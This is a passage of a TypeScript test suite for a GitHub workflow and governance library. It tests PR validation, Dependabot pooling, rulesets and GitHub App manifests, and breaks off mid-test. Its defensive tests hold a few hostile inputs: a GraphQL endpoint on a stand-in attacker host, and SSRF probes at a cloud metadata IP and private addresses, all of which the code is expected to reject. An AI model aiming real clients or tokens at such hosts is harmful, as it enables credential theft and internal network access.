/**
 * Copyright (c) 2026 Eggy
 * @author Muhammad Rendra <https://github.com/mnrendra>
 * @license MIT
 */
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { generateKeyPairSync } from 'node:crypto'
import { existsSync, mkdtempSync, mkdirSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { test } from 'node:test'
import * as BlueprintsModule from '../src/blueprints/index.ts'
import {
  buildSshSignedAnnotatedTagObject,
  deriveOpensshEd25519PublicKey,
  parseEd25519SigningPrivateKey,
  resolveCloudTagSignerConfig,
} from '../src/cloud-tag-signer.ts'
import {
  buildCodeRabbitYamlContent,
  buildFeaturesGuideMarkdown,
} from '../src/features-preset.ts'
import * as DistributionModule from '../src/distribution/index.ts'
import * as EnumsModule from '../src/enums/index.ts'
import {
  buildDependabotRollingPrBody,
  buildDesignSystemMarkdown,
  buildEggyAiAutopilotMarkdown,
  buildEggyDirectoryReadme,
  buildEggyDocsUrl,
  buildEggyGitflowStrictMarkdown,
  buildEggyTaskMandatoryChecklistMarkdown,
  buildPreCommitHookContent,
  buildDependabotPoolIssueBody,
  buildStandardVercelGitDeploymentEnabled,
  buildWorkflowFiles,
  createDefaultShadcnConfiguration,
  createGitopsGitHubClient,
  DEFAULT_DEPENDABOT_POOL_ISSUE_LABELS,
  DEFAULT_DEPENDABOT_POOL_LABEL_SPECS,
  DEFAULT_DEPENDABOT_POOL_PRIORITY,
  DEPENDABOT_ROLLING_PR_MARKER,
  EGGY_DOCS_DOMAINS,
  EGGY_LOCAL_DOCS_ORIGIN,
  EGGY_MANDATORY_TASK_RULES,
  EGGY_TASK_DOD_MARKER,
  ensureEggyTaskIssueBodyWithMandatoryChecklist,
  evaluateDependabotPromoteSafetyGuard,
  isDependabotPrSafeMinorOrPatch,
  isDependabotPromoteScheduleDue,
  isDependabotSecurityPrTargetingMain,
  isOfficialEggyFirstPartyDependabotUpdate,
  isSafeDependabotAutoMergeFilePath,
  isTrustedBotPullRequest,
  normalizeBrokerUrl,
  resolveDependabotPromoteConfig,
  resolveDependabotTargetBranch,
  resolveEggyDocsOrigin,
  resolveEggyDocsStage,
  resolveRepoEggyConfig,
  validateDependabotPoolBranch,
  CREATE_PAYMENT_GATEWAYS,
  DEFAULT_COMMIT_TYPES,
  EGGY_PRIMARY_PROJECT_TYPES,
  PUBLISHED_ACTION_REFS,
  RUNTIME_STAGE_IDS,
  SHADCN_STYLES,
  SOCIAL_IDENTITY_PROVIDERS,
  buildBranchMatrix,
  buildRulesetPayloads,
  applyRepositoryGovernance,
  formatUnprotectedRepositoryWarning,
  formatUnsupportedPrivateRepoRulesetsMessage,
  isGitHubDraftPrPlanRestrictionError,
  isGitHubRulesetPlanRestrictionError,
  UnsupportedPrivateRepoRulesetsError,
  KNOWN_EGGY_GITHUB_APPS,
  EGGY_STAGE_ENVIRONMENTS,
  resolveEggyAppSlugForUrl,
  resolveKnownEggyAppId,
  resolveEnvironmentEggyAppId,
  resolveEnvironmentBypassAppIds,
  coerceEnumValue,
  compareSemver,
  createDefaultUserConfiguration,
  decodeEggyCreatePresetToken,
  decodeShadcnPresetToken,
  encodeEggyCreatePresetToken,
  extractLinkedIssueNumbers,
  findLatestVersion,
  generateAllConfigurationArtifacts,
  generateChangelogMarkdown,
  isEnumValue,
  parseIssueOrPrTitle,
  parseSemver,
  resolveSeoIndexingPolicy,
  toBranchSlug,
  validatePullRequest,
} from '../src/index.ts'
import * as PresetsModule from '../src/presets/index.ts'
import * as ScaffoldingModule from '../src/scaffolding/index.ts'

test('@eggysh/core SemVer 2.0, GitFlow validation, & Conventional Commits changelog', () => {
  assert.equal(parseSemver('1.2.3')?.major, 1)
  assert.equal(compareSemver('1.0.0', '1.0.0-rc.1'), 1)
  assert.equal(findLatestVersion(['v0.1.0', 'v0.10.0', 'v0.2.0'])?.version, '0.10.0')

  const parsedTitle = parseIssueOrPrTitle('feat: add passkey login')
  assert.equal(parsedTitle?.kind, 'work')
  if (parsedTitle?.kind === 'work') {
    assert.equal(parsedTitle.type, 'feat')
    assert.equal(`${parsedTitle.type}/${toBranchSlug(parsedTitle.description)}`, 'feat/add-passkey-login')
  }

  const linked = extractLinkedIssueNumbers('Closes #12\n\nImplement WebAuthn FIDO2 passkey authentication.')
  assert.deepEqual(linked, [12])

  const prRes = validatePullRequest({
    prTitle: 'feat: add passkey login',
    prBody: 'Closes #12\n\nImplement WebAuthn FIDO2 passkey authentication.',
    baseRef: 'dev',
    headRef: 'feat/add-passkey-login',
    isSameRepo: true,
    linkedIssues: [
      {
        number: 12,
        title: 'feat: add passkey login',
        state: 'OPEN',
        authorAssociation: 'OWNER',
        isPullRequest: false,
      },
    ],
  })
  assert.equal(prRes.ok, true)

  const changelog = generateChangelogMarkdown({
    version: '0.2.0',
    previousTag: 'v0.1.0',
    currentTag: 'v0.2.0',
    repoWebUrl: 'https://github.com/eggysh/core',
    commits: [{ sha: 'abcdef1234567890', message: 'feat: extract zero-dependency @eggysh/core (#1)' }],
  })
  assert.match(changelog, /extract zero-dependency @eggysh\/core/)
})

test('@eggysh/core preset codecs, signed rulesets, eggysh/gitops workflow refs, & SEO v1.0.0 gate', () => {
  const shadcn = decodeShadcnPresetToken('b44FiwNyC')
  assert.equal(shadcn.style, 'maia')

  const decodedLegacyPreset = decodeEggyCreatePresetToken('e09m')
  const reencoded = encodeEggyCreatePresetToken(decodedLegacyPreset)
  assert.equal(reencoded.length, 9)
  assert.match(reencoded, /^e[0-9A-Za-z]{8}$/)
  assert.equal(decodeEggyCreatePresetToken(reencoded).architecture, decodedLegacyPreset.architecture)

  assert.match(PUBLISHED_ACTION_REFS.eggyAppPlaceholder, /^eggysh\/gitops@0{40} # v0\.3\.0$/)

  const cfg = createDefaultUserConfiguration('fullstack')
  cfg.owner = 'eggysh'
  cfg.repoName = 'demo-platform'
  cfg.workflowMode = 'unified-action'
  const artifacts = generateAllConfigurationArtifacts(cfg)
  const releaseWf = artifacts.find((f) => f.path === '.github/workflows/release.yml')
  assert.ok(releaseWf)
  assert.match(releaseWf.content, /uses:\s*eggysh\/gitops@/)

  const rulesets = buildRulesetPayloads({
    mode: 'personal',
    mainBranch: 'main',
    devBranch: 'dev',
    releaseBranch: 'release/v*',
    hotfixBranch: 'hotfix/v*',
  })
  assert.equal(rulesets.length, 5)

  assert.equal(
    resolveSeoIndexingPolicy({
      appEnv: 'production',
      appVersion: '0.1.0',
      appUrl: 'https://eggy.sh',
      requestHost: 'eggy.sh',
    }).allowIndexing,
    false
  )
  assert.equal(
    resolveSeoIndexingPolicy({
      appEnv: 'production',
      appVersion: '1.0.0',
      appUrl: 'https://eggy.sh',
      requestHost: 'eggy.sh',
    }).allowIndexing,
    true
  )
})

test('@eggysh/core Single Source of Truth enums (Rules A + B) & modular domain subpaths', () => {
  assert.equal(isEnumValue(DEFAULT_COMMIT_TYPES, 'feat'), true)
  assert.equal(isEnumValue(DEFAULT_COMMIT_TYPES, 'unknown-type'), false)
  assert.equal(coerceEnumValue(RUNTIME_STAGE_IDS, 'stg', 'dev'), 'stg')
  assert.equal(coerceEnumValue(RUNTIME_STAGE_IDS, 'invalid', 'dev'), 'dev')

  assert.equal(EGGY_PRIMARY_PROJECT_TYPES.length, 10)
  assert.equal(SOCIAL_IDENTITY_PROVIDERS.length, 14)
  assert.equal(SHADCN_STYLES.includes('maia'), true)
  assert.equal(CREATE_PAYMENT_GATEWAYS.includes('stripe'), true)
  assert.equal(CREATE_PAYMENT_GATEWAYS.includes('xendit'), true)

  // Rule A: every exported enum collection in @eggysh/core/enums is a pure readonly string array (never a legacy TS runtime enum object)
  for (const [key, val] of Object.entries(EnumsModule)) {
    if (key === 'isEnumValue' || key === 'coerceEnumValue') {
      assert.equal(typeof val, 'function')
      continue
    }
    assert.equal(Array.isArray(val), true, `Expected ${key} to be a readonly tuple array`)
    assert.equal(
      (val as readonly unknown[]).every((item) => typeof item === 'string'),
      true,
      `Expected every element of ${key} to be a string literal`
    )
  }

  // Rule B: private internal SaaS rate-limit/envelope constants must never leak into public @eggysh/core/enums
  const exportedKeys = Object.keys(EnumsModule)
  assert.equal(exportedKeys.some((k) => /INTERNAL_|ENVELOPE_PREFIX|RATE_LIMIT_BUCKET/i.test(k)), false)

  // Domain subpaths export cohesive APIs
  assert.equal(typeof PresetsModule.encodeEggyCreatePresetToken, 'function')
  assert.equal(typeof DistributionModule.buildFourStageDockerPublishWorkflowYaml, 'function')
  assert.equal(typeof BlueprintsModule.buildEggyDirectoryReadme, 'function')
  assert.equal(typeof ScaffoldingModule.generateAllConfigurationArtifacts, 'function')
})

test('@eggysh/core 5-Stage GitHub App manifests (1 Public + 4 Private) & auto-provisioner script', () => {
  const manifests = DistributionModule.buildFiveStageGitHubAppManifests({
    repoName: 'my-github-app',
    description: 'Automated PR reviewer',
    stageUrls: {
      prod: 'https://my-app.eggy.sh',
      hot: 'https://hot.my-app.eggy.sh',
      stg: 'https://stg.my-app.eggy.sh',
      dev: 'https://dev.my-app.eggy.sh',
    },
    permissionPreset: 'checks-and-prs',
    webhookEvents: 'pull_request,push',
  })

  assert.deepEqual(
    manifests.map((m) => m.stage),
    ['prod', 'hot', 'stg', 'dev', 'local']
  )
  assert.equal(manifests[0]!.isPublic, true)
  assert.equal(manifests.slice(1).every((m) => m.isPublic === false), true)
  assert.equal(manifests[4]!.webhookActive, false)
  assert.equal(manifests[4]!.appUrl, 'http://localhost:3000')
  assert.equal(manifests[4]!.envFile, '.env')

  for (const m of manifests) {
    assert.ok(m.name.length >= 1 && m.name.length <= 34)
    const parsed = JSON.parse(m.manifestJson) as {
      name: string
      public: boolean
      hook_attributes: { url: string; active: boolean }
      callback_urls: string[]
    }
    assert.equal(parsed.name, m.name)
    assert.equal(parsed.public, m.isPublic)
    assert.ok(parsed.hook_attributes.url.startsWith('https://'))
    assert.equal(parsed.hook_attributes.active, m.webhookActive)
    assert.equal(parsed.callback_urls[0], m.callbackUrl)
  }

  const eggySpecs = DistributionModule.buildFiveStageGitHubAppManifests({
    repoName: 'eggysh',
    exactBaseSlug: 'eggysh',
    stageUrls: {
      prod: 'https://eggy.sh',
      hot: 'https://hot.eggy.sh',
      stg: 'https://stg.eggy.sh',
      dev: 'https://dev.eggy.sh',
    },
  })
  assert.deepEqual(
    eggySpecs.map((s) => s.name),
    ['eggysh', 'eggysh-hot', 'eggysh-stg', 'eggysh-dev', 'eggysh-local']
  )

  const provisionScript = DistributionModule.buildGitHubAppProvisionScriptMjs({
    defaultOrg: 'eggysh',
    defaultRepoName: 'eggysh',
  })
  assert.equal(provisionScript.includes('shell: true'), false)
  assert.equal(provisionScript.includes("redirect: 'error'"), true)
  assert.equal(provisionScript.includes('AbortSignal.timeout'), true)
  assert.equal(provisionScript.includes('timingSafeEqual'), true)
})

test('core security hardening: workflow permissions, state-aware hook diff, GraphQL host pinning, & SSRF guard', () => {
  const hook = buildPreCommitHookContent(['main', 'dev'])
  assert.equal(hook.includes('--diff-filter=ACMRT'), true)
  assert.equal(hook.includes("awk '/^@@ /{h=1;next}"), true)
  assert.equal(hook.includes('.dev\\.vars'), true)

  const splitWorkflows = buildWorkflowFiles(createDefaultUserConfiguration('general'))
  const prYml = splitWorkflows.find((f: { path: string; content: string }) => f.path.endsWith('/pr.yml'))?.content ?? ''
  assert.equal(prYml.includes('checks: write'), true)
  assert.equal(prYml.includes('pull-requests: write'), true)

  assert.throws(
    () =>
      createGitopsGitHubClient({
        token: 'tok',
        repository: 'eggysh/core',
        apiUrl: 'https://api.github.com',
        graphqlUrl: 'https://evil.example.com/graphql',
      }),
    /must match GITHUB_API_URL host/
  )

  assert.throws(
    () => normalizeBrokerUrl('https://169.254.169.254'),
    /disallowed private or rebinding host/
  )
})

test('dependabot virtual draft pool config, security PR retarget guard, grouped dependabot.yml, & vercel suppression', () => {
  const defaultCfg = resolveRepoEggyConfig(null)
  assert.equal(defaultCfg.dependabotMode, 'draft-pool')

  const invalidModeCfg = resolveRepoEggyConfig(JSON.stringify({ dependabotMode: 'unexpected' }))
  assert.equal(invalidModeCfg.dependabotMode, 'draft-pool')

  const autoMergeCfg = resolveRepoEggyConfig(JSON.stringify({ dependabotMode: 'auto-merge' }))
  assert.equal(autoMergeCfg.dependabotMode, 'auto-merge')

  const devRule = defaultCfg.branchMatrix.targets.get('dev')
  assert.equal(
    isTrustedBotPullRequest({
      headRef: 'dependabot/npm_and_yarn/lodash-4.17.21',
      authorLogin: 'dependabot[bot]',
      authorType: 'Bot',
      isSameRepo: true,
      targetRule: devRule,
    }),
    true
  )
  assert.equal(
    isTrustedBotPullRequest({
      headRef: 'dependabot/npm_and_yarn/lodash-4.17.21',
      authorLogin: 'dependabot[bot]',
      authorType: 'User',
      isSameRepo: true,
      targetRule: devRule,
    }),
    false
  )
  assert.equal(
    isTrustedBotPullRequest({
      headRef: 'dependabot/npm_and_yarn/lodash-4.17.21',
      authorLogin: 'dependabot[bot]',
      authorType: 'Bot',
      isSameRepo: false,
      targetRule: devRule,
    }),
    false
  )

  assert.equal(
    isDependabotSecurityPrTargetingMain({
      headRef: 'dependabot/npm_and_yarn/lodash-4.17.21',
      baseRef: 'main',
      authorLogin: 'dependabot[bot]',
      authorType: 'Bot',
      isSameRepo: true,
      config: defaultCfg,
    }),
    true
  )
  assert.equal(
    isDependabotSecurityPrTargetingMain({
      headRef: 'dependabot/npm_and_yarn/lodash-4.17.21',
      baseRef: 'main',
      authorLogin: 'dependabot[bot]',
      authorType: 'User',
      isSameRepo: true,
      config: defaultCfg,
    }),
    false
  )
  assert.equal(
    isDependabotSecurityPrTargetingMain({
      headRef: 'dependabot/npm_and_yarn/lodash-4.17.21',
      baseRef: 'main',
      authorLogin: 'dependabot[bot]',
      authorType: 'Bot',
      isSameRepo: false,
      config: defaultCfg,
    }),
    false
  )
  assert.equal(
    isDependabotSecurityPrTargetingMain({
      headRef: 'feat/evil',
      baseRef: 'main',
      authorLogin: 'dependabot[bot]',
      authorType: 'Bot',
      isSameRepo: true,
      config: defaultCfg,
    }),
    false
  )
  assert.equal(
    isDependabotSecurityPrTargetingMain({
      headRef: 'dependabot/npm_and_yarn/lodash-4.17.21',
      baseRef: 'dev',
      authorLogin: 'dependabot[bot]',
      authorType: 'Bot',
      isSameRepo: true,
      config: defaultCfg,
    }),
    false
  )

  const artifacts = generateAllConfigurationArtifacts(createDefaultUserConfiguration('general'))
  const dependabotFile = artifacts.find((f) => f.path === '.github/dependabot.yml')?.content ?? ''
  assert.equal(dependabotFile.includes('npm-minor-and-patch:'), true)
  assert.equal(dependabotFile.includes('open-pull-requests-limit: 5'), true)
  assert.equal(dependabotFile.includes('day: monday'), true)
  assert.equal(dependabotFile.includes('- "dependencies"'), true)
  assert.match(dependabotFile, /cooldown:\n\s+default-days: 7\n\s+exclude:\n\s+- "eggysh\/\*"/)
  assert.match(dependabotFile, /cooldown:\n\s+default-days: 7\n\s+exclude:\n\s+- "@eggysh\/\*"/)
  assert.match(dependabotFile, /groups:\n\s+eggysh:\n\s+patterns:\n\s+- "eggysh\/\*"/)
  assert.match(dependabotFile, /groups:\n\s+eggysh:\n\s+patterns:\n\s+- "@eggysh\/\*"/)

  // Official Eggy first-party stable Dependabot classifier & zero-soak promotion guard
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: 'chore(deps): bump eggysh/gitops from 0.1.2 to 0.3.0',
    }),
    true
  )
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: 'chore(deps): bump @eggysh/cli from 0.3.0 to 1.0.0',
    }),
    true
  )
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: 'chore(deps): bump the eggysh group across 1 directory with 2 updates',
      body: 'Updates `@eggysh/core` from 0.2.0 to 0.3.0\nUpdates `@eggysh/cli` from 0.2.0 to 0.3.0',
    }),
    true
  )
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: 'chore(deps): bump @eggysh/core from 0.3.0 to 0.4.0-rc.1',
    }),
    false
  )
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: 'chore(deps): bump the eggysh group with 2 updates',
      body: 'Updates `@eggysh/core` from 0.2.0 to 0.3.0\nUpdates `hono` from 0.1.0 to 0.2.0',
    }),
    false
  )
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: 'chore(deps)!: bump @eggysh/core from 0.3.0 to 1.0.0',
    }),
    false
  )
  const eggyFastTrackGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: '.github/workflows/pr.yml',
        patch: '+      - uses: eggysh/gitops@587828086e617cb3d7e6e7f704deca8ca405d4ab # v0.3.0',
      },
    ],
    commitMessages: ['chore(deps): bump eggysh/gitops from 0.1.2 to 0.3.0'],
    latestPoolCommitAt: new Date().toISOString(),
    nowUtc: new Date(),
    policy: resolveDependabotPromoteConfig({ mode: 'auto-merge', poolSoakHours: 24 }),
  })
  assert.equal(eggyFastTrackGuard.isEggyFirstPartyOnly, true)
  assert.equal(eggyFastTrackGuard.safeForAutoMerge, true)
  assert.deepEqual(eggyFastTrackGuard.reasons, [])

  const eggyUnpinnedBlocked = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: '.github/workflows/pr.yml',
        patch: '+      - uses: eggysh/gitops@v0.3.0',
      },
    ],
    commitMessages: ['chore(deps): bump eggysh/gitops from 0.1.2 to 0.3.0'],
    latestPoolCommitAt: new Date().toISOString(),
    nowUtc: new Date(),
    policy: resolveDependabotPromoteConfig({ mode: 'auto-merge', poolSoakHours: 24 }),
  })
  assert.equal(eggyUnpinnedBlocked.isEggyFirstPartyOnly, true)
  assert.equal(eggyUnpinnedBlocked.safeForAutoMerge, false)
  assert.ok(eggyUnpinnedBlocked.reasons.includes('unpinned-workflow-action:.github/workflows/pr.yml'))

  const vercelDeployment = buildStandardVercelGitDeploymentEnabled()
  assert.equal(vercelDeployment['dependabot/**'], false)
  assert.equal(vercelDeployment['renovate/**'], false)
  assert.equal(vercelDeployment['stepsecurity/**'], false)

  // CodeRabbit SSRF, App-ID, & Cooldown regression assertions
  assert.throws(() => normalizeBrokerUrl('https://[::ffff:10.0.0.1]'), /disallowed/)
  assert.throws(() => normalizeBrokerUrl('https://foo.local.'), /disallowed/)
  assert.equal(resolveKnownEggyAppId('constructor'), null)
  assert.equal(
    resolveEnvironmentEggyAppId({ GITHUB_APP_ID: '6300616oops', GITHUB_APP_SLUG: 'eggysh' }),
    6149935
  )
  const customCooldownArtifacts = generateAllConfigurationArtifacts({
    ...createDefaultUserConfiguration('fullstack'),
    workflowMode: 'app' as const,
    dependabotPromote: { cooldownDays: 30 }
  })
  const customDependabotYml =
    customCooldownArtifacts.find((f) => f.path === '.github/dependabot.yml')?.content ?? ''
  assert.match(customDependabotYml, /default-days: 30/)
})

test('dependabotMode branch-pool: bot-only branchMatrix, Git D/F collision guard, SemVer minor/patch classifier, & 6th ruleset', () => {
  const poolCfg = resolveRepoEggyConfig(
    JSON.stringify({ dependabotMode: 'branch-pool' })
  )
  assert.equal(poolCfg.dependabotMode, 'branch-pool')
  assert.equal(poolCfg.dependabotPoolBranch, 'chore/dependabot')
  assert.equal(resolveDependabotTargetBranch(poolCfg), 'chore/dependabot')

  const poolRule = poolCfg.branchMatrix.targets.get('chore/dependabot')
  assert.ok(poolRule)
  assert.deepEqual(poolRule.allowedSources, [])
  assert.deepEqual(poolRule.allowedPrefixes, [])
  assert.equal(poolRule.allowedBots.length > 0, true)

  // Human PR targeting chore/dependabot is blocked
  const humanToPool = validatePullRequest({
    prTitle: 'feat: sneak code',
    prBody: 'Closes #1',
    baseRef: 'chore/dependabot',
    headRef: 'feat/sneak-code',
    isSameRepo: true,
    authorLogin: 'attacker',
    authorType: 'User',
    linkedIssues: [{ number: 1, title: 'feat: sneak code', state: 'open', isPullRequest: false }],
    branchMatrix: poolCfg.branchMatrix,
  })
  assert.equal(humanToPool.ok, false)

  // Verified dependabot[bot] PR targeting chore/dependabot is allowed
  const botToPool = validatePullRequest({
    prTitle: 'chore(deps): bump lodash from 4.17.20 to 4.17.21',
    prBody: '',
    baseRef: 'chore/dependabot',
    headRef: 'dependabot/npm_and_yarn/lodash-4.17.21',
    isSameRepo: true,
    authorLogin: 'dependabot[bot]',
    authorType: 'Bot',
    branchMatrix: poolCfg.branchMatrix,
  })
  assert.equal(botToPool.ok, true)

  // Git D/F collision guard rejects literal `dependabot` or `dependabot/*`
  assert.throws(
    () =>
      validateDependabotPoolBranch('dependabot', {
        mainBranch: 'main',
        devBranch: 'dev',
        hotfixBranch: 'hotfix',
      }),
    /collide with bot PR refs/
  )

  // SemVer minor/patch classifier fails closed on major, 0.x minor, and unknown bumps
  assert.equal(
    isDependabotPrSafeMinorOrPatch({ title: 'chore(deps): bump lodash from 4.17.20 to 4.17.21' }),
    true
  )
  assert.equal(
    isDependabotPrSafeMinorOrPatch({ title: 'chore(deps): bump react from 18.2.0 to 18.3.1' }),
    true
  )
  assert.equal(
    isDependabotPrSafeMinorOrPatch({
      title: 'chore(deps): bump the npm-minor-and-patch group with 4 updates',
      body: 'Updates lodash from 4.17.20 to 4.17.21\nUpdates zod from 3.23.0 to 3.23.8'
    }),
    true
  )
  assert.equal(
    isDependabotPrSafeMinorOrPatch({
      title: 'chore(deps): bump the codeql-action group with 2 updates'
    }),
    false
  )
  assert.throws(
    () =>
      validateDependabotPoolBranch('chore/dev/deps', {
        mainBranch: 'main',
        devBranch: 'chore/dev',
        hotfixBranch: 'hotfix'
      }),
    /protected branches/
  )
  assert.equal(
    isDependabotPrSafeMinorOrPatch({ title: 'chore(deps): bump react from 18.3.1 to 19.0.0' }),
    false
  )
  assert.equal(
    isDependabotPrSafeMinorOrPatch({ title: 'chore(deps): bump hono from 0.1.0 to 0.2.0' }),
    false
  )
  assert.equal(
    isDependabotPrSafeMinorOrPatch({ title: 'chore(deps): update dependencies' }),
    false
  )

  // Ruleset builder emits 5 rulesets by default, 6 when dependabotPoolBranch is set
  const defaultRulesets = buildRulesetPayloads({
    mode: 'personal',
    mainBranch: 'main',
    devBranch: 'dev',
  })
  assert.equal(defaultRulesets.length, 5)

  const poolRulesets = buildRulesetPayloads({
    mode: 'personal',
    mainBranch: 'main',
    devBranch: 'dev',
    dependabotPoolBranch: 'chore/dependabot',
    eggyAppId: 12345,
  })
  assert.equal(poolRulesets.length, 6)
  assert.equal(poolRulesets[5]?.name, 'Eggy dependabot Pool Protection')

  // Default scaffolding preset: Eggy App mode auto-enables `branch-pool` (`chore/dependabot`) + 6th ruleset,
  // while standalone Actions mode defaults to `draft-pool` (`dev`).
  const appArtifacts = generateAllConfigurationArtifacts({
    ...createDefaultUserConfiguration('general'),
    workflowMode: 'app',
  })
  const appEggyJson = JSON.parse(
    appArtifacts.find((f) => f.path === '.github/eggy.json')?.content ?? '{}'
  ) as { dependabotMode?: string; dependabotPoolBranch?: string }
  assert.equal(appEggyJson.dependabotMode, 'branch-pool')
  assert.equal(appEggyJson.dependabotPoolBranch, 'chore/dependabot')
  const appDependabot = appArtifacts.find((f) => f.path === '.github/dependabot.yml')?.content ?? ''
  assert.equal(appDependabot.includes('target-branch: "chore/dependabot"'), true)
  const appRulesetsPreview = JSON.parse(
    appArtifacts.find((f) => f.path === 'rulesets.preview.json')?.content ?? '[]'
  ) as Array<{ name?: string }>
  assert.equal(appRulesetsPreview.length, 6)
  assert.equal(appRulesetsPreview[5]?.name, 'Eggy dependabot Pool Protection')

  const actionsArtifacts = generateAllConfigurationArtifacts({
    ...createDefaultUserConfiguration('general'),
    workflowMode: 'split-actions',
  })
  const actionsEggyJson = JSON.parse(
    actionsArtifacts.find((f) => f.path === '.github/eggy.json')?.content ?? '{}'
  ) as { dependabotMode?: string; dependabotPoolBranch?: string }
  assert.equal(actionsEggyJson.dependabotMode, 'draft-pool')
  assert.equal(actionsEggyJson.dependabotPoolBranch, undefined)
  const actionsDependabot =
    actionsArtifacts.find((f) => f.path === '.github/dependabot.yml')?.content ?? ''
  assert.equal(actionsDependabot.includes('target-branch: "dev"'), true)
})

test('5-environment Eggy App registry, multi-app bypass_actors, and progressive 422 fallback', async () => {
  assert.equal(KNOWN_EGGY_GITHUB_APPS.eggysh, 6149935)
  assert.equal(KNOWN_EGGY_GITHUB_APPS['eggysh-hot'], 6300616)
  assert.equal(KNOWN_EGGY_GITHUB_APPS['eggysh-stg'], 6300614)
  assert.equal(KNOWN_EGGY_GITHUB_APPS['eggysh-dev'], 6151206)
  assert.equal(KNOWN_EGGY_GITHUB_APPS['eggysh-local'], 6300610)

  assert.equal(resolveKnownEggyAppId(' EGGYSH-STG '), 6300614)
  assert.equal(resolveKnownEggyAppId('unknown-app'), null)

  assert.equal(
    resolveEnvironmentEggyAppId({ GITHUB_APP_ID: '6300616', GITHUB_APP_SLUG: 'eggysh' }),
    6300616
  )
  assert.equal(
    resolveEnvironmentEggyAppId({ GITHUB_APP_SLUG: 'eggysh-local' }),
    6300610
  )
  assert.deepEqual(
    resolveEnvironmentBypassAppIds({
      GITHUB_APP_SLUG: 'eggysh-dev',
      EGGY_BYPASS_APP_IDS: '6149935, 6151206, invalid, 6300614, 0, -5'
    }),
    [6151206, 6149935, 6300614]
  )

  const multiAppRulesets = buildRulesetPayloads({
    mode: 'organization',
    mainBranch: 'main',
    devBranch: 'dev',
    dependabotPoolBranch: 'chore/dependabot',
    eggyAppId: 6151206,
    eggyAppIds: [6149935, 6151206, 6300614]
  })
  assert.equal(multiAppRulesets.length, 6)
  assert.deepEqual(multiAppRulesets[0]?.bypass_actors, [])
  assert.deepEqual(multiAppRulesets[3]?.bypass_actors, [])
  assert.deepEqual(multiAppRulesets[4]?.bypass_actors, [])
  const expectedActors = [
    { actor_id: 6151206, actor_type: 'Integration', bypass_mode: 'always' },
    { actor_id: 6149935, actor_type: 'Integration', bypass_mode: 'always' },
    { actor_id: 6300614, actor_type: 'Integration', bypass_mode: 'always' }
  ]
  assert.deepEqual(multiAppRulesets[1]?.bypass_actors, expectedActors)
  assert.deepEqual(multiAppRulesets[2]?.bypass_actors, expectedActors)
  assert.deepEqual(multiAppRulesets[5]?.bypass_actors, expectedActors)

  const putCalls: Array<{ path: string; actors: unknown[] }> = []
  const mockGh = {
    repository: 'eggysh/core',
    async rest<T = unknown>(
      path: string,
      opts?: { method?: string; body?: unknown }
    ): Promise<{ ok: boolean; status: number; data: T }> {
      if (path === '/repos/eggysh/core') {
        return { ok: true, status: 200, data: { default_branch: 'main', private: false } as T }
      }
      if (path === '/repos/eggysh/core/git/ref/heads/dev') {
        return { ok: true, status: 200, data: { object: { sha: 'abc1234' } } as T }
      }
      if (path.startsWith('/repos/eggysh/core/rulesets?')) {
        return {
          ok: true,
          status: 200,
          data: [
            { id: 1, name: 'Eggy main Protection' },
            { id: 2, name: 'Eggy dev Protection' },
            { id: 3, name: 'Eggy release Protection' },
            { id: 4, name: 'Eggy SemVer Tag Protection' },
            { id: 5, name: 'Eggy Floating Tag Protection' },
            { id: 6, name: 'Eggy dependabot Pool Protection' }
          ] as T
        }
      }
      if (opts?.method === 'PUT' && path.startsWith('/repos/eggysh/core/rulesets/')) {
        const body = opts.body as { bypass_actors?: unknown[] }
        const actors = Array.isArray(body?.bypass_actors) ? body.bypass_actors : []
        putCalls.push({ path, actors })
        if (actors.length > 1) {
          return { ok: false, status: 422, data: { message: 'Uninstalled secondary app' } as T }
        }
        return { ok: true, status: 200, data: {} as T }
      }
      return { ok: true, status: 200, data: {} as T }
    }
  }

  const govRes = await applyRepositoryGovernance(mockGh, {
    mode: 'personal',
    mainBranch: 'main',
    devBranch: 'dev',
    dependabotPoolBranch: 'chore/dependabot',
    eggyAppId: 6149935,
    eggyAppIds: [9999999]
  })
  assert.equal(govRes.rulesetsApplied, true)
  assert.equal(govRes.warnings.length, 0)
  assert.equal(putCalls.some((c) => c.path.endsWith('/rulesets/6') && c.actors.length === 1), true)

  assert.deepEqual(
    DEFAULT_DEPENDABOT_POOL_ISSUE_LABELS,
    ['dependencies', 'do-not-close']
  )
  assert.equal(DEFAULT_DEPENDABOT_POOL_LABEL_SPECS.length, 2)
  assert.equal(DEFAULT_DEPENDABOT_POOL_PRIORITY, 'Low')
  const poolBody = buildDependabotPoolIssueBody({
    owner: 'eggysh',
    repo: 'platform'
  })
  assert.match(poolBody, /\[`chore\/dependabot`\]\(https:\/\/github\.com\/eggysh\/platform\/tree\/chore\/dependabot\)/)
  assert.match(poolBody, /\[`dependabot\[bot\]`\]\(https:\/\/github\.com\/dependabot\)/)
  assert.match(poolBody, /\[`dev`\]\(https:\/\/github\.com\/eggysh\/platform\/tree\/dev\)/)
  assert.match(poolBody, /\[`eggy deps promote`\]\(https:\/\/docs\.eggy\.sh\/cli\/deps#promote\)/)
  assert.match(poolBody, /\[`eggy dependabot promote`\]\(https:\/\/docs\.eggy\.sh\/cli\/dependabot#promote\)/)
  assert.match(poolBody, /\[`chore: dependabot`\]\(https:\/\/github\.com\/eggysh\/platform\/compare\/dev\.\.\.chore\/dependabot\)/)
  assert.match(poolBody, /> \[!IMPORTANT\]/)
  assert.match(poolBody, /automatically closed/)
  assert.match(poolBody, /automatically deleted/)
  assert.match(poolBody, /automatically creates a fresh/)
  assert.doesNotMatch(poolBody, /permanently/i)
  assert.match(poolBody, /<!-- eggy-existing-branch: chore\/dependabot -->/)

  const defaultReadinessMd = ScaffoldingModule.buildProductionReadinessMarkdown({
    repoName: 'demo',
    mainBranch: 'main',
    devBranch: 'dev'
  })
  assert.match(defaultReadinessMd, /updates with a 7-day supply-chain cooldown targeting `dev` active\./)

